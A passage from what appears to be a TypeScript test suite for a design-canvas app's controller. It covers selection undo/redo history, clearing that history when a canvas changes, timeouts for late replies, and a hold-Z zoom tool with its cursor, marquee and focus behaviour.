    h.controller.onToast = text => toasts.push(text);
    h.controller.onSelectionStatus = text => statuses.push(text);
    try {
      h.layout({ document: "doc1" });
      h.receive({ type: "select", seq: 1, targets: [targetA] });
      h.receive({ type: "select", seq: 2, targets: [targetB] });
      h.receive({ type: "select", seq: 3, targets: [targetC] });

      // Undo from C -> tries B -> all missing -> skips to A -> applies A without toast.
      h.controller.undoSelection();
      const tryB = lastSelectAnchor(h)!;
      expect(tryB.anchors).toEqual([{ doanId: "b", selector: '[data-doan-id="b"]' }]);
      h.receive({ type: "select", seq: tryB.seq, answer: "select-anchor", targets: [] });

      const tryA = lastSelectAnchor(h)!;
      expect(tryA.anchors).toEqual([{ doanId: "a", selector: '[data-doan-id="a"]' }]);
      h.receive({ type: "select", seq: tryA.seq, answer: "select-anchor", targets: [targetA] });
      expect(selectionIds(h)).toEqual(["a"]);
      expect(toasts).toEqual([]);
      expect(h.state().notice).toBe("");
      expect(statuses).toEqual(["1 selected"]);

      // Redo from A -> tries B (missing) -> tries C (missing) -> no step remains -> restores A without toast/status.
      h.controller.redoSelection();
      const redoB = lastSelectAnchor(h)!;
      h.receive({ type: "select", seq: redoB.seq, answer: "select-anchor", targets: [] });
      const redoC = lastSelectAnchor(h)!;
      h.receive({ type: "select", seq: redoC.seq, answer: "select-anchor", targets: [] });
      const restoreA = lastSelectAnchor(h)!;
      expect(restoreA.anchors).toEqual([{ doanId: "a", selector: '[data-doan-id="a"]' }]);
      h.receive({ type: "select", seq: restoreA.seq, answer: "select-anchor", targets: [targetA] });
      expect(selectionIds(h)).toEqual(["a"]);
      expect(toasts).toEqual([]);
      expect(h.state().notice).toBe("");
      expect(statuses).toEqual(["1 selected"]);
    } finally { h.controller.dispose(); }
  });

  it("clears via clear command on an empty step without re-recording, and keeps original anchors after partial match", () => {
    const h = selectionHarness();
    const statuses: string[] = [];
    h.controller.onSelectionStatus = text => statuses.push(text);
    try {
      h.layout({ document: "doc1" });
      h.receive({ type: "select", seq: 1, targets: [targetA, targetB] });
      h.receive({ type: "select", seq: 2, targets: [targetC] });

      // Undo to [A, B], canvas finds only A: applies A, keeps [A, B] in history.
      h.controller.undoSelection();
      const first = lastSelectAnchor(h)!;
      expect(first.anchors).toEqual([{ doanId: "a", selector: '[data-doan-id="a"]' }, { doanId: "b", selector: '[data-doan-id="b"]' }]);
      h.receive({ type: "select", seq: first.seq, answer: "select-anchor", targets: [targetA] });
      expect(selectionIds(h)).toEqual(["a"]);
      expect(statuses).toEqual(["1 selected"]);

      // Redo to C, then undo again: step still asks for both A and B.
      h.controller.redoSelection();
      const toC = lastSelectAnchor(h)!;
      h.receive({ type: "select", seq: toC.seq, answer: "select-anchor", targets: [targetC] });
      h.controller.undoSelection();
      const again = lastSelectAnchor(h)!;
      expect(again.anchors).toEqual([{ doanId: "a", selector: '[data-doan-id="a"]' }, { doanId: "b", selector: '[data-doan-id="b"]' }]);
      h.receive({ type: "select", seq: again.seq, answer: "select-anchor", targets: [targetA, targetB] });

      // Undo to entries[0] (empty): sends clear directly, announces Nothing selected, and does not re-record empty.
      h.controller.undoSelection();
      expect(posted(h).at(-1)).toMatchObject({ type: "clear" });
      expect(h.state().selections).toEqual([]);
      expect(statuses.at(-1)).toBe("Nothing selected");
      // Redo returns to [A, B] (empty was not re-recorded as a new person clear).
      h.controller.redoSelection();
      const back = lastSelectAnchor(h)!;
      expect(back.anchors).toEqual([{ doanId: "a", selector: '[data-doan-id="a"]' }, { doanId: "b", selector: '[data-doan-id="b"]' }]);
    } finally { h.controller.dispose(); }
  });

  it("clears history when findHostKey changes and keeps it across reload, same-ID move and Overview round-trip", () => {
    const h = selectionHarness();
    try {
      h.layout({ document: "doc1" });
      h.receive({ type: "select", seq: 1, targets: [targetA] });
      h.receive({ type: "select", seq: 2, targets: [targetB] });

      // Same-ID move preserves history.
      const movedRow = { ...h.row, path: ".doan/canvases/moved.html", url: "http://localhost/t/k/f/.doan/canvases/moved.html" };
      h.controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 1, canvases: [movedRow, h.other] }]);
      h.layout({ document: "doc2", href: movedRow.url });
      const reanchorCmd = lastSelectAnchor(h)!;
      h.receive({ type: "select", seq: reanchorCmd.seq, href: movedRow.url, answer: "select-anchor", targets: [targetB] });
      h.controller.undoSelection();
      const afterMove = lastSelectAnchor(h)!;
      expect(afterMove.anchors).toEqual([{ doanId: "a", selector: '[data-doan-id="a"]' }]);
      h.receive({ type: "select", seq: afterMove.seq, href: movedRow.url, answer: "select-anchor", targets: [targetA] });

      // Overview -> same canvas preserves history; undo restores A (selection before leaving).
      h.controller.showOverview();
      h.controller.openCanvas("/repo", movedRow);
      h.layout({ document: "doc3", href: movedRow.url });
      h.controller.undoSelection();
      const afterOverview = lastSelectAnchor(h)!;
      expect(afterOverview.anchors).toEqual([{ doanId: "a", selector: '[data-doan-id="a"]' }]);
      h.receive({ type: "select", seq: afterOverview.seq, href: movedRow.url, answer: "select-anchor", targets: [targetA] });

      // Same path with changed canvas ID clears history.
      const reIdRow = { ...movedRow, id: "different-id" };
      h.controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 2, canvases: [reIdRow, h.other] }]);
      h.layout({ document: "doc4", href: reIdRow.url });
      const beforeCount = posted(h).filter(m => m.type === "select-anchor").length;
      h.controller.undoSelection();
      expect(posted(h).filter(m => m.type === "select-anchor")).toHaveLength(beforeCount);

      // Switching to another canvas and back clears history.
      h.receive({ type: "select", seq: 1, href: reIdRow.url, targets: [targetA] });
      h.controller.openCanvas("/repo", h.other);
      h.layout({ document: "doc5", href: h.other.url });
      h.controller.openCanvas("/repo", reIdRow);
      h.layout({ document: "doc6", href: reIdRow.url });
      const countBack = posted(h).filter(m => m.type === "select-anchor").length;
      h.controller.undoSelection();
      expect(posted(h).filter(m => m.type === "select-anchor")).toHaveLength(countBack);
    } finally { h.controller.dispose(); }
  });

  it("drops queued history steps if an overlay opens or a drag starts before the pending reply arrives", () => {
    const h = selectionHarness();
    try {
      h.layout({ document: "doc1" });
      h.receive({ type: "select", seq: 1, targets: [targetA] });
      h.receive({ type: "select", seq: 2, targets: [targetB] });
      h.receive({ type: "select", seq: 3, targets: [targetC] });

      h.controller.undoSelection();
      h.controller.undoSelection();
      const firstCmd = lastSelectAnchor(h)!;
      // A menu/popover opens while waiting for the first undo reply.
      (h.doc as { querySelector: () => unknown }).querySelector = () => ({});
      h.receive({ type: "select", seq: firstCmd.seq, answer: "select-anchor", targets: [targetB] });
      expect(selectionIds(h)).toEqual(["b"]);
      // The queued second undo must not fire while the menu/popover is open.
      expect(posted(h).filter(m => m.type === "select-anchor")).toHaveLength(1);
    } finally { h.controller.dispose(); }
  });

  it("does not record a late controlSelection reply arriving after the 2 s timeout", async () => {
    vi.useFakeTimers();
    const h = selectionHarness();
    try {
      h.layout({ document: "doc1" });
      h.receive({ type: "select", seq: 1, targets: [targetA] });
      h.receive({ type: "select", seq: 2, targets: [targetB] });
      // Undo to A so B sits in redo.
      h.controller.undoSelection();
      const toA = lastSelectAnchor(h)!;
      h.receive({ type: "select", seq: toA.seq, answer: "select-anchor", targets: [targetA] });

      // App control selects C, then times out after 2 s before the canvas replies.
      const ctrl = h.controller.controlSelection({ root: "/repo", path: h.row.path, document: "doc1" }, { kind: "select", anchor: { doanId: "c", selector: '[data-doan-id="c"]' } });
      const ctrlCmd = lastSelectAnchor(h)!;
      vi.advanceTimersByTime(2000);
      expect((await ctrl).outcome).toBe("timeout");

      // Late control reply arrives after timeout: applies C without recording or dropping redo.
      h.receive({ type: "select", seq: ctrlCmd.seq, answer: "select-anchor", targets: [targetC] });
      expect(selectionIds(h)).toEqual(["c"]);

      // First undo returns to A (the recorded step), and redo still returns to B.
      h.controller.undoSelection();
      const backToA = lastSelectAnchor(h)!;
      expect(backToA.anchors).toEqual([{ doanId: "a", selector: '[data-doan-id="a"]' }]);
      h.receive({ type: "select", seq: backToA.seq, answer: "select-anchor", targets: [targetA] });

      h.controller.redoSelection();
      const redoToB = lastSelectAnchor(h)!;
      expect(redoToB.anchors).toEqual([{ doanId: "b", selector: '[data-doan-id="b"]' }]);
    } finally { h.controller.dispose(); vi.useRealTimers(); }
  });

  it("drops pending history with a clear on Hand or pick, and lets an in-flight step complete when Capture starts", () => {
    const h = selectionHarness();
    const statuses: string[] = [];
    h.controller.onSelectionStatus = text => statuses.push(text);
    try {
      h.layout({ document: "doc1" });
      h.receive({ type: "select", seq: 1, targets: [targetA] });
      h.receive({ type: "clear", seq: 2 });

      // Empty selection -> ⌘Z -> Hand before reply: clear advances seq and late reply neither selects nor records.
      h.controller.undoSelection();
      const handCmd = lastSelectAnchor(h)!;
      h.controller.setTool("hand");
      h.receive({ type: "select", seq: handCmd.seq, answer: "select-anchor", targets: [targetA] });
      expect(selectionIds(h)).toEqual([]);

      // Empty selection -> Select -> ⌘Z -> pick before reply: clear advances seq and late reply neither selects nor records.
      h.controller.setTool("select");
      h.controller.undoSelection();
      const pickCmd = lastSelectAnchor(h)!;
      expect(pickCmd.anchors).toEqual([{ doanId: "a", selector: '[data-doan-id="a"]' }]);
      expect(h.controller.pick()).toBe(true);
      h.receive({ type: "select", seq: pickCmd.seq, answer: "select-anchor", targets: [targetA] });
      expect(selectionIds(h)).toEqual([]);
      h.controller.cancelPick();

      // Non-empty selection -> ⌘Z (+ queued second ⌘Z) -> Capture before reply:
      // Capture keeps the selection, so the in-flight step completes normally (renderer, outline, inspector and canvas agree)
      // while any queued follow-up step is dropped during capture.
      h.receive({ type: "select", seq: (pickCmd.seq as number) + 2, targets: [targetA] });
      h.receive({ type: "select", seq: (pickCmd.seq as number) + 3, targets: [targetB] });
      const sentBeforeCapture = posted(h).filter(m => m.type === "select-anchor").length;
      h.controller.undoSelection();
      h.controller.undoSelection();
      const captureCmd = lastSelectAnchor(h)!;
      expect(captureCmd.anchors).toEqual([{ doanId: "a", selector: '[data-doan-id="a"]' }]);
      expect(h.controller.startCapture()).toBe(true);

      h.receive({ type: "select", seq: captureCmd.seq, answer: "select-anchor", targets: [targetA] });
      expect(selectionIds(h)).toEqual(["a"]);
      expect(h.state().selection?.element?.doanId).toBe("a");
      expect(statuses).toEqual(["1 selected"]);
      expect(posted(h).filter(m => m.type === "select-anchor")).toHaveLength(sentBeforeCapture + 1);

      // Exiting Capture keeps the index at A (redo returns to B) and a Shift-click from the canvas's [A] base agrees.
      h.controller.cancelCapture();
      h.controller.redoSelection();
      const redoToB = lastSelectAnchor(h)!;
      expect(redoToB.anchors).toEqual([{ doanId: "b", selector: '[data-doan-id="b"]' }]);
      h.receive({ type: "select", seq: redoToB.seq, answer: "select-anchor", targets: [targetB] });
      h.controller.undoSelection();
      const backToA = lastSelectAnchor(h)!;
      h.receive({ type: "select", seq: backToA.seq, answer: "select-anchor", targets: [targetA] });
      h.receive({ type: "select", seq: (backToA.seq as number) + 1, targets: [targetA, targetC] });
      expect(selectionIds(h)).toEqual(["a", "c"]);
    } finally { h.controller.dispose(); }
  });
});

// Figma's hold-Z zoom tool and ⌥Z zoom out (https://www.nobledesktop.com/shortcuts/figma/mac): PRODUCT §5 item 2 'Toolbar'.
describe("the held Z zoom", () => {
  afterEach(() => { vi.useRealTimers(); vi.unstubAllGlobals(); });
  type H = ReturnType<typeof selectionHarness>;
  const harness = () => { const h = selectionHarness(); h.layout({ document: "doc" }); return h; };
  const keyEvent = (type: "keydown" | "keyup", code: string, over: Record<string, unknown> = {}) => {
    const { target, ...rest } = over;
    const key = code === "Space" ? " " : code === "Escape" ? "Escape" : code === "Alt" ? "Alt" : code.slice(3).toLowerCase();
    const event = Object.assign(new Event(type, { cancelable: true }), { code: code === "Alt" ? "AltLeft" : code, key, ...rest });
    if (target !== undefined) Object.defineProperty(event, "target", { get: () => target });
    return event;
  };
  const press = (h: H, code: string, over?: Record<string, unknown>) => { const event = keyEvent("keydown", code, over); h.host.dispatchEvent(event); return event; };
  const release = (h: H, code: string, over?: Record<string, unknown>) => { const event = keyEvent("keyup", code, over); h.host.dispatchEvent(event); return event; };
  const zoomLayer = (h: H) => h.layer.after.mock.calls[0]?.[0] as (EventTarget & { hidden: boolean; className: string; dataset: Record<string, string>; children: { hidden: boolean; className: string; style: Record<string, string> }[]; captured: Set<number> }) | undefined;
  const zoomShown = (h: H) => { const layer = zoomLayer(h); return layer !== undefined && !layer.hidden ? (layer.dataset.zoom ?? "") : null; };
  const pointer = (h: H, type: string, over: Record<string, unknown> = {}) => {
    const event = Object.assign(new Event(type, { cancelable: true }), { button: 0, pointerId: 1, clientX: 0, clientY: 0, altKey: false, ...over });
    zoomLayer(h)!.dispatchEvent(event);
    return event;
  };
  const click = (h: H, x: number, y: number, over: Record<string, unknown> = {}) => {
    pointer(h, "pointerdown", { clientX: x, clientY: y, ...over });
    pointer(h, "pointerup", { clientX: x, clientY: y, ...over });
  };
  const posted = (h: H) => h.current().contentWindow.postMessage.mock.calls.map(call => call[0] as Record<string, unknown>);
  const cursors = (h: H) => posted(h).filter(m => m.type === "hover-zoom").map(m => m.zoom);
  const canvasKey = (h: H, key: string, over: Record<string, unknown> = {}) => h.receive({ type: "key", key, seq: 0, ...over });

  it("raises the capture layer with the zoom-in cursor while Z is held, and its release changes nothing else", () => {
    const h = harness();
    try {
      h.select(1);
      expect(press(h, "KeyZ").defaultPrevented).toBe(true);
      expect(zoomShown(h)).toBe("in");
      expect(zoomLayer(h)!.className).toBe("capture-layer");
      expect(zoomLayer(h)!.children[0]!.className).toBe("capture-marquee");
      expect(h.layer.hidden).toBe(true);
      expect(press(h, "KeyZ", { repeat: true }).defaultPrevented).toBe(true);
      expect(release(h, "KeyZ").defaultPrevented).toBe(true);
      expect(zoomShown(h)).toBeNull();
      expect(h.state()).toMatchObject({ tool: "select", capturing: false, picking: false });
      expect(h.state().selection).toMatchObject({ element: h.target.element });
      expect(posted(h).some(message => message.type === "clear")).toBe(false);
    } finally { h.controller.dispose(); }
  });

  it("a click zooms in one step around the pointer, and with ⌥ zooms out one step", () => {
    const h = harness();
    try {
      press(h, "KeyZ");
      const before = h.controller.currentView();
      click(h, 200, 150);
      const zoomed = h.controller.currentView();
      expect(zoomed.scale).toBeCloseTo(before.scale * 1.25);
      expect(boardToScreen(zoomed, screenToBoard(before, { x: 200, y: 150 }))).toEqual({ x: expect.closeTo(200), y: expect.closeTo(150) });
      click(h, 200, 150, { altKey: true });
      expect(h.controller.currentView().scale).toBeCloseTo(before.scale);
      expect(zoomShown(h)).toBe("in");
    } finally { h.controller.dispose(); }
  });

  it("shows the zoom-out cursor while ⌥ is held with Z, before or after it", () => {
    const h = harness();
    try {
      press(h, "KeyZ", { altKey: true });
      expect(zoomShown(h)).toBe("out");
      release(h, "Alt");
      expect(zoomShown(h)).toBe("in");
      press(h, "Alt", { altKey: true });
      expect(zoomShown(h)).toBe("out");
      release(h, "KeyZ", { altKey: true });
      expect(zoomShown(h)).toBeNull();
      expect(cursors(h)).toEqual(["out", "in", "out", "none"]);
    } finally { h.controller.dispose(); }
  });

  it("a primary drag draws the capture marquee and fits the area on release", () => {
    const h = harness();
    try {
      press(h, "KeyZ");
      const before = h.controller.currentView();
      const marquee = zoomLayer(h)!.children[0]!;
      pointer(h, "pointerdown", { clientX: 100, clientY: 100 });
      pointer(h, "pointermove", { clientX: 300, clientY: 200 });
      expect(marquee.hidden).toBe(false);
      expect(marquee.style).toMatchObject({ left: "100px", top: "100px", width: "200px", height: "100px" });
      pointer(h, "pointerup", { clientX: 300, clientY: 200 });
      expect(marquee.hidden).toBe(true);
      expect(h.controller.currentView()).toEqual(areaView({ x: 100, y: 100, width: 200, height: 100 }, { width: 800, height: 600 }, FIT_INSET, before));
      // A secondary button draws nothing.
      const after = h.controller.currentView();
      pointer(h, "pointerdown", { button: 2, clientX: 0, clientY: 0 });
      pointer(h, "pointerup", { button: 2, clientX: 0, clientY: 0 });
      expect(h.controller.currentView()).toEqual(after);
    } finally { h.controller.dispose(); }
  });

  it("a Z released during a drag lets the drag finish, then returns to the tool", () => {
    const h = harness();
    try {
      press(h, "KeyZ");
      const before = h.controller.currentView();
      pointer(h, "pointerdown", { clientX: 100, clientY: 100 });
      pointer(h, "pointermove", { clientX: 300, clientY: 200 });
      release(h, "KeyZ");
      expect(zoomShown(h)).toBe("in");
      pointer(h, "pointerup", { clientX: 300, clientY: 200 });
      expect(h.controller.currentView()).not.toEqual(before);
      expect(zoomShown(h)).toBeNull();
    } finally { h.controller.dispose(); }
  });

  it("in Hand takes over the hand layer and gives it back on release, keeping the selection", () => {
    const h = harness();
    try {
      press(h, "KeyH");
      expect(h.layer.hidden).toBe(false);
      press(h, "KeyZ");
      expect(h.layer.hidden).toBe(true);
      expect(zoomShown(h)).toBe("in");
      click(h, 10, 10);
      release(h, "KeyZ");
      expect(h.state().tool).toBe("hand");
      expect(h.layer.hidden).toBe(false);
      expect(zoomShown(h)).toBeNull();
    } finally { h.controller.dispose(); }
  });

  it("a held Space pans over a held Z", () => {
    const h = harness();
    try {
      press(h, "KeyZ");
      press(h, "Space");
      expect(zoomShown(h)).toBeNull();
      expect(h.layer.hidden).toBe(false);
      release(h, "Space");
      expect(zoomShown(h)).toBe("in");
    } finally { h.controller.dispose(); }
  });

  it("is ignored during a pick and in capture mode, with ⌘, and in a text field", () => {
    const h = harness();
    try {
      h.controller.pick();
      press(h, "KeyZ");
      expect(h.state().picking).toBe(true);
      expect(zoomShown(h)).toBeNull();
      release(h, "KeyZ");
      h.controller.cancelPick();
      expect(h.controller.startCapture()).toBe(true);
      press(h, "KeyZ");
      expect(zoomShown(h)).toBe("");
      release(h, "KeyZ");
      h.controller.cancelCapture();
      expect(press(h, "KeyZ", { metaKey: true }).defaultPrevented).toBe(false);
      expect(press(h, "KeyZ", { target: { tagName: "TEXTAREA", isContentEditable: false } }).defaultPrevented).toBe(false);
      expect(zoomShown(h)).toBeNull();
    } finally { h.controller.dispose(); }
  });

  // The app document holds the cursor after a move over the layer; Chromium shows the canvas's again only once the
  // iframe's own cursor value changes (POSTMORTEM 2026-11-13).
  it("releasing Z in Select changes the iframe's cursor value two frames later", () => {
    const h = harness();
    try {
      const start = h.current().style.cursor;
      press(h, "KeyZ");
      h.nextFrame(); h.nextFrame();
      expect(h.current().style.cursor).toBe(start);
      release(h, "KeyZ");
      h.nextFrame();
      expect(h.current().style.cursor).toBe(start);
      h.nextFrame();
      expect(h.current().style.cursor).toBe("default");
    } finally { h.controller.dispose(); }
  });

  it("a Z held across a new document or a reload does not act on the board that comes", () => {
    const h = harness();
    try {
      press(h, "KeyZ");
      pointer(h, "pointerdown", { clientX: 100, clientY: 100 });
      h.layout({ document: "other" });
      expect(zoomShown(h)).toBeNull();
      press(h, "KeyZ");
      h.controller.command("reload");
      expect(zoomShown(h)).toBeNull();
    } finally { h.controller.dispose(); }
  });

  it("⌥ let go outside the app turns the cursor back to zoom-in when the pointer comes back", () => {
    const h = harness();
    try {
      press(h, "KeyZ", { altKey: true });
      expect(zoomShown(h)).toBe("out");
      h.host.dispatchEvent(Object.assign(new Event("pointermove"), { altKey: false }));
      expect(zoomShown(h)).toBe("in");
    } finally { h.controller.dispose(); }
  });

  it("Z down from the canvas counts only while its iframe has focus; Z up always counts; the app losing focus lets it go", () => {
    const h = harness();
    try {
      canvasKey(h, "Z", { down: true });
      expect(zoomShown(h)).toBeNull();
      h.doc.activeElement = h.current();
      canvasKey(h, "Z", { down: true });
      expect(zoomShown(h)).toBe("in");
      h.doc.activeElement = null;
      canvasKey(h, "Z", { down: false });
      expect(zoomShown(h)).toBeNull();
      press(h, "KeyZ");
      h.doc.hasFocus = () => false;
      h.host.dispatchEvent(new Event("blur"));
      expect(zoomShown(h)).toBeNull();
    } finally { h.controller.dispose(); }
  });
});
